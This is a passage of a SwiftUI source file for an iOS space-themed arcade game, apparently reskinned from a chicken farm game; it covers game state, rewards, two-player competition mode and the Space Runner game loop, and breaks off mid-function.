//
//  ContentView.swift
//  TH66
//
//  Created by IGOR on 13/09/2025.
//

import SwiftUI

// MARK: - Color Theme
extension Color {
    static let warmYellow = Color(hex: "FFD166")
    static let farmBeige = Color(hex: "FFF3E0")
    static let barnRed = Color(hex: "E63946")
    static let skyBlue = Color(hex: "118AB2")
    static let leafGreen = Color(hex: "06D6A0")
    static let deepBrown = Color(hex: "6D4C41")
    
    init(hex: String) {
        let hex = hex.trimmingCharacters(in: CharacterSet.alphanumerics.inverted)
        var int: UInt64 = 0
        Scanner(string: hex).scanHexInt64(&int)
        let a, r, g, b: UInt64
        switch hex.count {
        case 3: // RGB (12-bit)
            (a, r, g, b) = (255, (int >> 8) * 17, (int >> 4 & 0xF) * 17, (int & 0xF) * 17)
        case 6: // RGB (24-bit)
            (a, r, g, b) = (255, int >> 16, int >> 8 & 0xFF, int & 0xFF)
        case 8: // ARGB (32-bit)
            (a, r, g, b) = (int >> 24, int >> 16 & 0xFF, int >> 8 & 0xFF, int & 0xFF)
        default:
            (a, r, g, b) = (1, 1, 1, 0)
        }
        self.init(
            .sRGB,
            red: Double(r) / 255,
            green: Double(g) / 255,
            blue:  Double(b) / 255,
            opacity: Double(a) / 255
        )
    }
}

// MARK: - Data Models
struct GameStatistics: Codable {
    var gamesPlayed: Int = 0
    var bestScore: Int = 0
    var totalFeathers: Int = 0
    var totalEggs: Int = 0
    var unlockedStickers: Set<String> = []
    var currentLevel: Int = 1
    var totalCoins: Int = 0
}

struct PlayerScore: Codable, Identifiable {
    let id = UUID()
    var playerName: String
    var score: Int
    var gameType: String
    var level: Int
    var date: Date
    
    init(playerName: String, score: Int, gameType: String, level: Int) {
        self.playerName = playerName
        self.score = score
        self.gameType = gameType
        self.level = level
        self.date = Date()
    }
}

struct CompetitionSession: Codable {
    var player1Name: String
    var player2Name: String
    var player1Scores: [PlayerScore] = []
    var player2Scores: [PlayerScore] = []
    var currentPlayer: Int = 1 // 1 or 2
    var roundsToPlay: Int = 3
    var currentRound: Int = 1
    
    var player1TotalScore: Int {
        player1Scores.reduce(0) { $0 + $1.score }
    }
    
    var player2TotalScore: Int {
        player2Scores.reduce(0) { $0 + $1.score }
    }
    
    var winner: String? {
        if currentRound > roundsToPlay {
            if player1TotalScore > player2TotalScore {
                return player1Name
            } else if player2TotalScore > player1TotalScore {
                return player2Name
            } else {
                return "Draw"
            }
        }
        return nil
    }
}

enum RewardType: String, CaseIterable, Codable {
    case feather = "Energy Core"
    case egg = "Space Crystal"
    case sticker = "Space Badge"
}

struct Reward: Identifiable {
    let id = UUID()
    let type: RewardType
    let name: String
    let description: String
    let isUnlocked: Bool
    let requiredScore: Int
    
    static let allRewards = [
        Reward(type: .feather, name: "First Launch", description: "Complete your first mission", isUnlocked: false, requiredScore: 1),
        Reward(type: .feather, name: "Space Walker", description: "Score 50 points", isUnlocked: false, requiredScore: 50),
        Reward(type: .feather, name: "Cosmic Dancer", description: "Score 100 points", isUnlocked: false, requiredScore: 100),
        Reward(type: .egg, name: "Lucky Crystal", description: "Play 5 games", isUnlocked: false, requiredScore: 5),
        Reward(type: .egg, name: "Quantum Crystal", description: "Score 200 points", isUnlocked: false, requiredScore: 200),
        Reward(type: .sticker, name: "Space Cadet", description: "Complete 10 games", isUnlocked: false, requiredScore: 10),
        Reward(type: .sticker, name: "Rocket Pilot", description: "Score 150 points", isUnlocked: false, requiredScore: 150),
        Reward(type: .sticker, name: "Galaxy Commander", description: "Score 300 points", isUnlocked: false, requiredScore: 300)
    ]
}

// MARK: - Game Manager
class GameManager: ObservableObject {
    @Published var statistics = GameStatistics()
    @Published var hasCompletedOnboarding = false
    @Published var currentScreen: AppScreen = .onboarding
    @Published var unlockedRewards: [Reward] = []
    @Published var competitionSession: CompetitionSession?
    @Published var allScores: [PlayerScore] = []
    @Published var isCompetitionMode = false
    
    enum AppScreen {
        case onboarding
        case main
        case gameMenu
        case chickenRun
        case memoryMatch
        case rewards
        case settings
        case competition
        case scoreBoard
    }
    
    init() {
        loadData()
    }
    
    func completeOnboarding() {
        hasCompletedOnboarding = true
        currentScreen = .main
        saveData()
    }
    
    func finishGame(score: Int, gameType: String = "Chicken Run") {
        statistics.gamesPlayed += 1
        if score > statistics.bestScore {
            statistics.bestScore = score
        }
        
        // Level progression
        let newLevel = min(10, (statistics.bestScore / 50) + 1)
        if newLevel > statistics.currentLevel {
            statistics.currentLevel = newLevel
        }
        
        // Add coins based on score and level
        let coinsEarned = score + (statistics.currentLevel * 10)
        statistics.totalCoins += coinsEarned
        
        // Save score
        let playerScore = PlayerScore(
            playerName: isCompetitionMode ? (competitionSession?.currentPlayer == 1 ? competitionSession?.player1Name ?? "Player 1" : competitionSession?.player2Name ?? "Player 2") : "Solo Player",
            score: score,
            gameType: gameType,
            level: statistics.currentLevel
        )
        
        allScores.append(playerScore)
        
        // Handle competition mode
        if isCompetitionMode, var session = competitionSession {
            if session.currentPlayer == 1 {
                session.player1Scores.append(playerScore)
                session.currentPlayer = 2
            } else {
                session.player2Scores.append(playerScore)
                session.currentPlayer = 1
                session.currentRound += 1
            }
            competitionSession = session
        }
        
        // Award rewards based on score and games played
        checkAndUnlockRewards()
        saveData()
    }
    
    func startCompetition(player1: String, player2: String, rounds: Int = 3) {
        competitionSession = CompetitionSession(
            player1Name: player1,
            player2Name: player2,
            roundsToPlay: rounds
        )
        isCompetitionMode = true
        currentScreen = .gameMenu
    }
    
    func endCompetition() {
        isCompetitionMode = false
        competitionSession = nil
        currentScreen = .main
    }
    
    func getCurrentPlayerName() -> String {
        if isCompetitionMode, let session = competitionSession {
            return session.currentPlayer == 1 ? session.player1Name : session.player2Name
        }
        return "Player"
    }
    
    func getDifficultyMultiplier() -> Double {
        return 1.0 + (Double(statistics.currentLevel - 1) * 0.3)
    }
    
    private func checkAndUnlockRewards() {
        for reward in Reward.allRewards {
            let shouldUnlock: Bool
            switch reward.type {
            case .feather, .egg:
                shouldUnlock = statistics.bestScore >= reward.requiredScore
            case .sticker:
                shouldUnlock = statistics.gamesPlayed >= reward.requiredScore || statistics.bestScore >= reward.requiredScore
            }
            
            if shouldUnlock && !unlockedRewards.contains(where: { $0.id == reward.id }) {
                var unlockedReward = reward
                unlockedReward = Reward(type: reward.type, name: reward.name, description: reward.description, isUnlocked: true, requiredScore: reward.requiredScore)
                unlockedRewards.append(unlockedReward)
                
                // Update statistics
                switch reward.type {
                case .feather:
                    statistics.totalFeathers += 1
                case .egg:
                    statistics.totalEggs += 1
                case .sticker:
                    statistics.unlockedStickers.insert(reward.name)
                }
            }
        }
    }
    
    func resetProgress() {
        statistics = GameStatistics()
        unlockedRewards = []
        hasCompletedOnboarding = false
        currentScreen = .onboarding
        saveData()
    }
    
    func saveData() {
        if let encoded = try? JSONEncoder().encode(statistics) {
            UserDefaults.standard.set(encoded, forKey: "GameStatistics")
        }
        if let encoded = try? JSONEncoder().encode(allScores) {
            UserDefaults.standard.set(encoded, forKey: "AllScores")
        }
        if let session = competitionSession, let encoded = try? JSONEncoder().encode(session) {
            UserDefaults.standard.set(encoded, forKey: "CompetitionSession")
        }
        UserDefaults.standard.set(hasCompletedOnboarding, forKey: "HasCompletedOnboarding")
        UserDefaults.standard.set(isCompetitionMode, forKey: "IsCompetitionMode")
    }
    
    private func loadData() {
        if let data = UserDefaults.standard.data(forKey: "GameStatistics"),
           let decoded = try? JSONDecoder().decode(GameStatistics.self, from: data) {
            statistics = decoded
        }
        
        if let data = UserDefaults.standard.data(forKey: "AllScores"),
           let decoded = try? JSONDecoder().decode([PlayerScore].self, from: data) {
            allScores = decoded
        }
        
        if let data = UserDefaults.standard.data(forKey: "CompetitionSession"),
           let decoded = try? JSONDecoder().decode(CompetitionSession.self, from: data) {
            competitionSession = decoded
        }
        
        hasCompletedOnboarding = UserDefaults.standard.bool(forKey: "HasCompletedOnboarding")
        isCompetitionMode = UserDefaults.standard.bool(forKey: "IsCompetitionMode")
        
        if hasCompletedOnboarding {
            currentScreen = .main
        }
        checkAndUnlockRewards()
    }
}

// MARK: - Onboarding Screen
struct OnboardingScreen: View {
    @ObservedObject var gameManager: GameManager
    @State private var currentPage = 0
    @State private var animateChicken = false
    @State private var animateFeathers = false
    @State private var animateEggs = false
    
    let pages = [
        OnboardingPage(
            title: "Welcome to Space!",
            description: "Pilot your rocket through cosmic challenges and collect stellar rewards!",
            imageName: "🚀"
        ),
        OnboardingPage(
            title: "Collect Energy Cores",
            description: "Gather powerful energy cores by mastering space navigation!",
            imageName: "⚡"
        ),
        OnboardingPage(
            title: "Discover Cosmic Treasures",
            description: "Unlock rare crystals and space badges on your journey!",
            imageName: "🔮"
        )
    ]
    
    var body: some View {
        GeometryReader { geometry in
            ScrollView {
                VStack(spacing: 0) {
                    TabView(selection: $currentPage) {
                        ForEach(0..<pages.count, id: \.self) { index in
                            OnboardingPageView(page: pages[index], geometry: geometry)
                                .tag(index)
                        }
                    }
                    .tabViewStyle(PageTabViewStyle(indexDisplayMode: .automatic))
                    .frame(height: geometry.size.height * 0.8)
                    
                    VStack(spacing: 20) {
                        Button(action: {
                            gameManager.completeOnboarding()
                        }) {
                            Text("Start Your Adventure!")
                                .font(.title2)
                                .fontWeight(.bold)
                                .foregroundColor(.white)
                                .frame(maxWidth: .infinity)
                                .padding(.vertical, 16)
                                .background(
                                    RoundedRectangle(cornerRadius: 25)
                                        .fill(Color.barnRed)
                                        .shadow(color: Color.black.opacity(0.2), radius: 5, x: 0, y: 3)
                                )
                        }
                        .scaleEffect(animateChicken ? 1.05 : 1.0)
                        .animation(.easeInOut(duration: 1.5).repeatForever(autoreverses: true), value: animateChicken)
                        .padding(.horizontal, 30)
                    }
                    .frame(height: geometry.size.height * 0.2)
                }
            }
        }
        .background(
            LinearGradient(
                gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
        .onAppear {
            animateChicken = true
        }
    }
}

struct OnboardingPage {
    let title: String
    let description: String
    let imageName: String
}

struct OnboardingPageView: View {
    let page: OnboardingPage
    let geometry: GeometryProxy
    @State private var animateElements = false
    
    var body: some View {
        VStack(spacing: 30) {
            Spacer()
            
            Text(page.imageName)
                .font(.system(size: 120))
                .scaleEffect(animateElements ? 1.1 : 0.9)
                .rotationEffect(.degrees(animateElements ? 5 : -5))
                .animation(.easeInOut(duration: 2).repeatForever(autoreverses: true), value: animateElements)
            
            Text(page.title)
                .font(.largeTitle)
                .fontWeight(.bold)
                .foregroundColor(.deepBrown)
                .multilineTextAlignment(.center)
                .opacity(animateElements ? 1.0 : 0.7)
                .animation(.easeInOut(duration: 1.5).repeatForever(autoreverses: true), value: animateElements)
            
            Text(page.description)
                .font(.body)
                .foregroundColor(.deepBrown.opacity(0.8))
                .multilineTextAlignment(.center)
                .padding(.horizontal, 40)
                .lineLimit(3)
                .minimumScaleFactor(0.8)
            
            Spacer()
        }
        .onAppear {
            animateElements = true
        }
    }
}

// MARK: - Main Menu Screen
struct MainMenuScreen: View {
    @ObservedObject var gameManager: GameManager
    @State private var animateFeathers = false
    
    var body: some View {
        GeometryReader { geometry in
            ScrollView {
                VStack(spacing: 30) {
                    Spacer(minLength: 50)
                    
                    // Title
                    VStack(spacing: 10) {
                        Text("🚀")
                            .font(.system(size: 80))
                            .scaleEffect(animateFeathers ? 1.1 : 0.9)
                            .animation(.easeInOut(duration: 2).repeatForever(autoreverses: true), value: animateFeathers)
                        
                        Text("SpaceQuest")
                            .font(.largeTitle)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                            .multilineTextAlignment(.center)
                        
                        Text("Cosmic Adventure Awaits!")
                            .font(.title2)
                            .foregroundColor(.deepBrown.opacity(0.7))
                            .multilineTextAlignment(.center)
                    }
                    
                    Spacer(minLength: 30)
                    
                    // Menu Buttons
                    VStack(spacing: 20) {
                        MenuButton(
                            title: "Play Solo",
                            icon: "🎮",
                            color: .barnRed,
                            action: { 
                                gameManager.isCompetitionMode = false
                                gameManager.currentScreen = .gameMenu 
                            }
                        )
                        
                        MenuButton(
                            title: "Competition",
                            icon: "⚔️",
                            color: .skyBlue,
                            action: { gameManager.currentScreen = .competition }
                        )
                        
                        MenuButton(
                            title: "Scoreboard",
                            icon: "📊",
                            color: .leafGreen,
                            action: { gameManager.currentScreen = .scoreBoard }
                        )
                        
                        MenuButton(
                            title: "Rewards",
                            icon: "🏆",
                            color: Color(hex: "FF6B35"),
                            action: { gameManager.currentScreen = .rewards }
                        )
                        
                        MenuButton(
                            title: "Settings",
                            icon: "⚙️",
                            color: .deepBrown,
                            action: { gameManager.currentScreen = .settings }
                        )
                    }
                    .padding(.horizontal, 40)
                    
                    Spacer(minLength: 50)
                    
                    // Stats Preview
                    HStack(spacing: 20) {
                        StatCard(title: "Games", value: "\(gameManager.statistics.gamesPlayed)", icon: "🎯")
                        StatCard(title: "Best Score", value: "\(gameManager.statistics.bestScore)", icon: "⭐")
                        StatCard(title: "Feathers", value: "\(gameManager.statistics.totalFeathers)", icon: "🪶")
                    }
                    .padding(.horizontal, 20)
                    
                    Spacer(minLength: 30)
                }
                .frame(minHeight: geometry.size.height)
            }
        }
        .background(
            LinearGradient(
                gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
        .onAppear {
            animateFeathers = true
        }
    }
}

struct MenuButton: View {
    let title: String
    let icon: String
    let color: Color
    let action: () -> Void
    @State private var isPressed = false
    
    var body: some View {
        Button(action: {
            withAnimation(.spring(response: 0.3, dampingFraction: 0.6)) {
                isPressed = true
            }
            DispatchQueue.main.asyncAfter(deadline: .now() + 0.1) {
                isPressed = false
                action()
            }
        }) {
            HStack {
                Text(icon)
                    .font(.title)
                Text(title)
                    .font(.title2)
                    .fontWeight(.semibold)
                Spacer()
            }
            .foregroundColor(.white)
            .padding(.horizontal, 20)
            .padding(.vertical, 16)
            .background(
                RoundedRectangle(cornerRadius: 15)
                    .fill(color)
                    .shadow(color: Color.black.opacity(0.2), radius: 5, x: 0, y: 3)
            )
        }
        .scaleEffect(isPressed ? 0.95 : 1.0)
        .animation(.spring(response: 0.3, dampingFraction: 0.6), value: isPressed)
    }
}

struct StatCard: View {
    let title: String
    let value: String
    let icon: String
    
    var body: some View {
        VStack(spacing: 8) {
            Text(icon)
                .font(.title)
            Text(value)
                .font(.title2)
                .fontWeight(.bold)
                .foregroundColor(.deepBrown)
            Text(title)
                .font(.caption)
                .foregroundColor(.deepBrown.opacity(0.7))
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 12)
                .fill(Color.white.opacity(0.8))
                .shadow(color: Color.black.opacity(0.1), radius: 3, x: 0, y: 2)
        )
    }
}

// MARK: - Game Menu Screen
struct GameMenuScreen: View {
    @ObservedObject var gameManager: GameManager
    @State private var animateElements = false
    
    var body: some View {
        GeometryReader { geometry in
            VStack(spacing: 0) {
                // Fixed Header
                VStack(spacing: 20) {
                    HStack {
                        Button("← Back") {
                            if gameManager.isCompetitionMode {
                                gameManager.currentScreen = .competition
                            } else {
                                gameManager.currentScreen = .main
                            }
                        }
                        .foregroundColor(.deepBrown)
                        .font(.headline)
                        
                        Spacer()
                        
                        VStack {
                            Text("Choose Game")
                                .font(.largeTitle)
                                .fontWeight(.bold)
                                .foregroundColor(.deepBrown)
                                .multilineTextAlignment(.center)
                                .lineLimit(1)
                                .minimumScaleFactor(0.7)
                            
                            if gameManager.isCompetitionMode {
                                Text("Competition Mode")
                                    .font(.subheadline)
                                    .foregroundColor(.barnRed)
                                    .padding(.horizontal, 12)
                                    .padding(.vertical, 4)
                                    .background(
                                        RoundedRectangle(cornerRadius: 8)
                                            .fill(Color.barnRed.opacity(0.2))
                                    )
                                    .lineLimit(1)
                            }
                        }
                        
                        Spacer()
                        
                        VStack(alignment: .trailing) {
                            Text("Level \(gameManager.statistics.currentLevel)")
                                .font(.caption)
                                .foregroundColor(.deepBrown)
                            Text("💰 \(gameManager.statistics.totalCoins)")
                                .font(.caption)
                                .foregroundColor(.leafGreen)
                        }
                    }
                    .padding()
                    
                    if gameManager.isCompetitionMode, let session = gameManager.competitionSession {
                        CompetitionStatusView(session: session)
                            .padding(.horizontal)
                    }
                }
                .background(
                    LinearGradient(
                        gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                        startPoint: .topLeading,
                        endPoint: .bottomTrailing
                    )
                )
                
                // Scrollable Content
                ScrollView {
                    VStack(spacing: 30) {
                        Spacer(minLength: 20)
                        
                        // Game Options
                        VStack(spacing: 20) {
                        GameOptionCard(
                            title: "Space Runner",
                            subtitle: "Navigate through space!",
                            icon: "🚀",
                            difficulty: "Level \(gameManager.statistics.currentLevel)",
                            color: .barnRed,
                            action: { gameManager.currentScreen = .chickenRun }
                        )
                        
                        GameOptionCard(
                            title: "Galaxy Match",
                            subtitle: "Match space objects!",
                            icon: "🛸",
                            difficulty: "Mind Challenge",
                            color: .skyBlue,
                            action: { gameManager.currentScreen = .memoryMatch }
                        )
                        }
                        .padding(.horizontal, 20)
                        
                        Spacer(minLength: 50)
                    }
                    .frame(minWidth: geometry.size.width)
                }
            }
        }
        .background(
            LinearGradient(
                gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
        .onAppear {
            animateElements = true
        }
    }
}

struct CompetitionStatusView: View {
    let session: CompetitionSession
    
    var body: some View {
        VStack(spacing: 12) {
            Text("Round \(session.currentRound) of \(session.roundsToPlay)")
                .font(.headline)
                .foregroundColor(.deepBrown)
            
            HStack(spacing: 20) {
                PlayerStatusCard(
                    name: session.player1Name,
                    score: session.player1TotalScore,
                    isActive: session.currentPlayer == 1
                )
                
                Text("VS")
                    .font(.title2)
                    .fontWeight(.bold)
                    .foregroundColor(.barnRed)
                
                PlayerStatusCard(
                    name: session.player2Name,
                    score: session.player2TotalScore,
                    isActive: session.currentPlayer == 2
                )
            }
            
            if session.currentRound <= session.roundsToPlay {
                Text("\(session.currentPlayer == 1 ? session.player1Name : session.player2Name)'s turn")
                    .font(.subheadline)
                    .foregroundColor(.leafGreen)
                    .padding(.horizontal, 12)
                    .padding(.vertical, 6)
                    .background(
                        RoundedRectangle(cornerRadius: 12)
                            .fill(Color.leafGreen.opacity(0.2))
                    )
            }
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 15)
                .fill(Color.white.opacity(0.9))
                .shadow(color: Color.black.opacity(0.1), radius: 5, x: 0, y: 3)
        )
    }
}

struct PlayerStatusCard: View {
    let name: String
    let score: Int
    let isActive: Bool
    
    var body: some View {
        VStack(spacing: 8) {
            Text(name)
                .font(.headline)
                .foregroundColor(isActive ? .barnRed : .deepBrown)
                .fontWeight(isActive ? .bold : .semibold)
            
            Text("\(score)")
                .font(.title2)
                .fontWeight(.bold)
                .foregroundColor(.leafGreen)
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 10)
                .fill(isActive ? Color.barnRed.opacity(0.1) : Color.gray.opacity(0.1))
                .overlay(
                    RoundedRectangle(cornerRadius: 10)
                        .stroke(isActive ? Color.barnRed : Color.gray, lineWidth: 2)
                )
        )
    }
}

struct GameOptionCard: View {
    let title: String
    let subtitle: String
    let icon: String
    let difficulty: String
    let color: Color
    let action: () -> Void
    @State private var isPressed = false
    
    var body: some View {
        Button(action: {
            withAnimation(.spring(response: 0.3, dampingFraction: 0.6)) {
                isPressed = true
            }
            DispatchQueue.main.asyncAfter(deadline: .now() + 0.1) {
                isPressed = false
                action()
            }
        }) {
            HStack(spacing: 20) {
                Text(icon)
                    .font(.system(size: 50))
                
                VStack(alignment: .leading, spacing: 8) {
                    Text(title)
                        .font(.title2)
                        .fontWeight(.bold)
                        .foregroundColor(.white)
                    
                    Text(subtitle)
                        .font(.body)
                        .foregroundColor(.white.opacity(0.9))
                    
                    Text(difficulty)
                        .font(.caption)
                        .foregroundColor(.white.opacity(0.7))
                        .padding(.horizontal, 8)
                        .padding(.vertical, 4)
                        .background(
                            RoundedRectangle(cornerRadius: 6)
                                .fill(Color.white.opacity(0.2))
                        )
                }
                
                Spacer()
                
                Image(systemName: "chevron.right")
                    .font(.title2)
                    .foregroundColor(.white.opacity(0.7))
            }
            .padding()
            .background(
                RoundedRectangle(cornerRadius: 15)
                    .fill(color)
                    .shadow(color: Color.black.opacity(0.2), radius: 8, x: 0, y: 4)
            )
        }
        .scaleEffect(isPressed ? 0.95 : 1.0)
        .animation(.spring(response: 0.3, dampingFraction: 0.6), value: isPressed)
    }
}

// MARK: - Chicken Run Game Screen
struct ChickenRunScreen: View {
    @ObservedObject var gameManager: GameManager
    @State private var chickenPosition: CGFloat = 0
    @State private var obstacles: [Obstacle] = []
    @State private var collectibles: [Collectible] = []
    @State private var score = 0
    @State private var gameRunning = false
    @State private var gameOver = false
    @State private var gameTimer: Timer?
    @State private var animateFeathers = false
    @State private var showNewReward = false
    @State private var newRewardText = ""
    @State private var level = 1
    @State private var lives = 3
    @State private var invulnerable = false
    
    let gameWidth: CGFloat = 280
    let gameHeight: CGFloat = 400
    let chickenSize: CGFloat = 35
    let obstacleSize: CGFloat = 30
    let collectibleSize: CGFloat = 25
    
    var body: some View {
        GeometryReader { geometry in
            VStack(spacing: 0) {
                // Header
                VStack(spacing: 10) {
                    HStack {
                        Button("← Back") {
                            endGame()
                            gameManager.currentScreen = .gameMenu
                        }
                        .foregroundColor(.deepBrown)
                        .font(.headline)
                        
                        Spacer()
                        
                        if gameManager.isCompetitionMode {
                            Text("\(gameManager.getCurrentPlayerName())")
                                .font(.headline)
                                .fontWeight(.bold)
                                .foregroundColor(.barnRed)
                        }
                        
                        Spacer()
                        
                        Text("Score: \(score)")
                            .font(.headline)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                    }
                    
                    HStack {
                        // Lives
                        HStack(spacing: 4) {
                            ForEach(0..<3, id: \.self) { index in
                                Text("❤️")
                                    .font(.title3)
                                    .opacity(index < lives ? 1.0 : 0.3)
                                    .scaleEffect(index < lives ? 1.0 : 0.8)
                            }
                        }
                        
                        Spacer()
                        
                        Text("Level \(level)")
                            .font(.subheadline)
                            .fontWeight(.semibold)
                            .foregroundColor(.leafGreen)
                            .padding(.horizontal, 8)
                            .padding(.vertical, 4)
                            .background(
                                RoundedRectangle(cornerRadius: 8)
                                    .fill(Color.leafGreen.opacity(0.2))
                            )
                        
                        Spacer()
                        
                        Text("Speed: \(String(format: "%.1f", gameManager.getDifficultyMultiplier()))x")
                            .font(.caption)
                            .foregroundColor(.skyBlue)
                    }
                }
                .padding()
                
                // Game Area
                ZStack {
                    // Background
                    RoundedRectangle(cornerRadius: 20)
                        .fill(
                            LinearGradient(
                                gradient: Gradient(colors: [Color.farmBeige, Color.warmYellow.opacity(0.3)]),
                                startPoint: .top,
                                endPoint: .bottom
                            )
                        )
                        .frame(width: gameWidth, height: gameHeight)
                        .overlay(
                            RoundedRectangle(cornerRadius: 20)
                                .stroke(Color.deepBrown, lineWidth: 3)
                        )
                    
                // Rocket
                Text(invulnerable ? "✨🚀✨" : "🚀")
                    .font(.system(size: chickenSize))
                    .position(
                        x: gameWidth/2 + chickenPosition,
                        y: gameHeight - chickenSize
                    )
                    .opacity(invulnerable ? 0.7 : 1.0)
                    .animation(.easeInOut(duration: 0.2), value: chickenPosition)
                    .animation(.easeInOut(duration: 0.3).repeatCount(invulnerable ? 6 : 0), value: invulnerable)
                    
                    // Obstacles
                    ForEach(obstacles) { obstacle in
                        Text(obstacle.emoji)
                            .font(.system(size: obstacleSize))
                            .position(x: obstacle.x, y: obstacle.y)
                            .shadow(color: Color.black.opacity(0.3), radius: 2, x: 1, y: 1)
                    }
                    
                    // Collectibles
                    ForEach(collectibles) { collectible in
                        Text(collectible.emoji)
                            .font(.system(size: collectibleSize))
                            .position(x: collectible.x, y: collectible.y)
                            .scaleEffect(collectible.isSpecial ? 1.3 : 1.0)
                            .shadow(color: collectible.isSpecial ? Color.yellow : Color.clear, radius: collectible.isSpecial ? 4 : 0)
                    }
                    
                    // Floating feathers animation
                    if animateFeathers && !gameRunning {
                        ForEach(0..<3, id: \.self) { i in
                            Text("🪶")
                                .font(.system(size: 16))
                                .position(
                                    x: CGFloat.random(in: 40...(gameWidth-40)),
                                    y: CGFloat.random(in: 40...(gameHeight-40))
                                )
                                .opacity(0.4)
                                .animation(
                                    .easeInOut(duration: 4)
                                    .repeatForever(autoreverses: true)
                                    .delay(Double(i) * 0.8),
                                    value: animateFeathers
                                )
                        }
                    }
                }
                .frame(width: gameWidth, height: gameHeight)
                
                // Controls
                if !gameRunning && !gameOver {
                    VStack(spacing: 15) {
                        Text("🚀 Space Runner 🚀")
                            .font(.title2)
                            .fontWeight(.bold)
                            .foregroundColor(.deepBrown)
                        
                        Text("Navigate through space, collect crystals!")
                            .font(.body)
                            .foregroundColor(.deepBrown.opacity(0.7))
                        
                        Button("Start Game") {
                            startGame()
                        }
                        .font(.title2.bold())
                        .foregroundColor(.white)
                        .padding(.horizontal, 40)
                        .padding(.vertical, 12)
                        .background(
                            RoundedRectangle(cornerRadius: 20)
                                .fill(Color.barnRed)
                                .shadow(color: Color.black.opacity(0.2), radius: 5, x: 0, y: 3)
                        )
                    }
                } else if gameRunning {
                    VStack(spacing: 20) {
                        HStack(spacing: 60) {
                            Button(action: { moveChicken(left: true) }) {
                                VStack {
                                    Image(systemName: "arrow.left")
                                        .font(.title)
                                    Text("Left")
                                        .font(.caption)
                                }
                                .foregroundColor(.white)
                                .padding()
                                .background(Circle().fill(Color.skyBlue))
                                .shadow(color: Color.black.opacity(0.2), radius: 3, x: 0, y: 2)
                            }
                            
                            Button(action: { moveChicken(left: false) }) {
                                VStack {
                                    Image(systemName: "arrow.right")
                                        .font(.title)
                                    Text("Right")
                                        .font(.caption)
                                }
                                .foregroundColor(.white)
                                .padding()
                                .background(Circle().fill(Color.skyBlue))
                                .shadow(color: Color.black.opacity(0.2), radius: 3, x: 0, y: 2)
                            }
                        }
                        
                        Button("Pause") {
                            pauseGame()
                        }
                        .font(.headline)
                        .foregroundColor(.white)
                        .padding(.horizontal, 20)
                        .padding(.vertical, 8)
                        .background(
                            RoundedRectangle(cornerRadius: 12)
                                .fill(Color.deepBrown)
                        )
                    }
                } else if gameOver {
                    GameOverView(
                        score: score,
                        level: level,
                        isNewRecord: score > gameManager.statistics.bestScore,
                        onPlayAgain: {
                            resetGame()
                            startGame()
                        },
                        onMainMenu: {
                            resetGame()
                            gameManager.currentScreen = .gameMenu
                        }
                    )
                }
                
                Spacer()
            }
        }
        .background(
            LinearGradient(
                gradient: Gradient(colors: [Color.warmYellow, Color.farmBeige]),
                startPoint: .topLeading,
                endPoint: .bottomTrailing
            )
        )
        .onAppear {
            animateFeathers = true
            level = gameManager.statistics.currentLevel
            lives = 3
        }
        .alert("New Reward Unlocked!", isPresented: $showNewReward) {
            Button("Awesome!") { }
        } message: {
            Text(newRewardText)
        }
    }
    
    func startGame() {
        gameRunning = true
        gameOver = false
        score = 0
        chickenPosition = 0
        obstacles = []
        collectibles = []
        lives = 3
        level = gameManager.statistics.currentLevel
        invulnerable = false
        
        let difficulty = gameManager.getDifficultyMultiplier()
        let baseInterval = 0.08
        let gameInterval = baseInterval / difficulty
        
        // Game loop
        gameTimer = Timer.scheduledTimer(withTimeInterval: gameInterval, repeats: true) { timer in
            if !gameRunning {
                timer.invalidate()
                return
            }
            
            updateGame()
        }
    }
    
    func updateGame() {
        // Update score
        score += 1
        
        // Level progression
        let newLevel = min(10, (score / 200) + gameManager.statistics.currentLevel)
        if newLevel > level {
            level = newLevel
        }
        
        let difficulty = gameManager.getDifficultyMultiplier()
        let obstacleSpeed = 3.0 + (difficulty * 2.0)
        let spawnRate = max(15, Int(30 - (difficulty * 3)))
        
        // Spawn obstacles
        if Int.random(in: 0...spawnRate) == 0 {
            let obstacleX = CGFloat.random(in: (obstacleSize/2)...(gameWidth - obstacleSize/2))
            obstacles.append(Obstacle(
                x: obstacleX,
                y: 0,
                emoji: ["🌌", "☄️", "🛸", "🌟", "⭐"].randomElement()!
            ))
        }
        
        // Spawn collectibles
        if Int.random(in: 0...40) == 0 {
            let collectibleX = CGFloat.random(in: (collectibleSize/2)...(gameWidth - collectibleSize/2))
            let isSpecial = Int.random(in: 0...10) == 0
            collectibles.append(Collectible(
                x: collectibleX,
                y: 0,
                emoji: isSpecial ? "💎" : ["🔮", "⚡", "🌠"].randomElement()!,
                points: isSpecial ? 50 : 10,
                isSpecial: isSpecial
            ))
        }
        
        // Move obstacles
        obstacles = obstacles.compactMap { obstacle in
            var newObstacle = obstacle
            newObstacle.y += obstacleSpeed
            
            // Check collision with chicken
            let chickenX = gameWidth/2 + chickenPosition
            let chickenY = gameHeight - chickenSize
            
            if !invulnerable && 
               abs(newObstacle.x - chickenX) < (obstacleSize/2 + chickenSize/2) && 
               abs(newObstacle.y - chickenY) < (obstacleSize/2 + chickenSize/2) {
                hitObstacle()
                return nil
            }
            
            return newObstacle.y < gameHeight + obstacleSize ? newObstacle : nil
        }
        
        // Move collectibles
        collectibles = collectibles.compactMap { collectible in
            var newCollectible = collectible
            newCollectible.y += obstacleSpeed * 0.8
            
            // Check collection
            let chickenX = gameWidth/2 + chickenPosition
            let chickenY = gameHeight - chickenSize
            
            if abs(newCollectible.x - chickenX) < (collectibleSize/2 + chickenSize/2) && 
               abs(newCollectible.y - chickenY) < (collectibleSize/2 + chickenSize/2) {
                collectItem(collectible)
                return nil
            }
            
            return newCollectible.y < gameHeight + collectibleSize ? newCollectible : nil
        }
    }
    
    func hitObstacle() {
        if invulnerable { return }
        
        lives -= 1
        invulnerable = true
        
        // Invulnerability period
        DispatchQueue.main.asyncAfter(deadline: .now() + 1.5) {
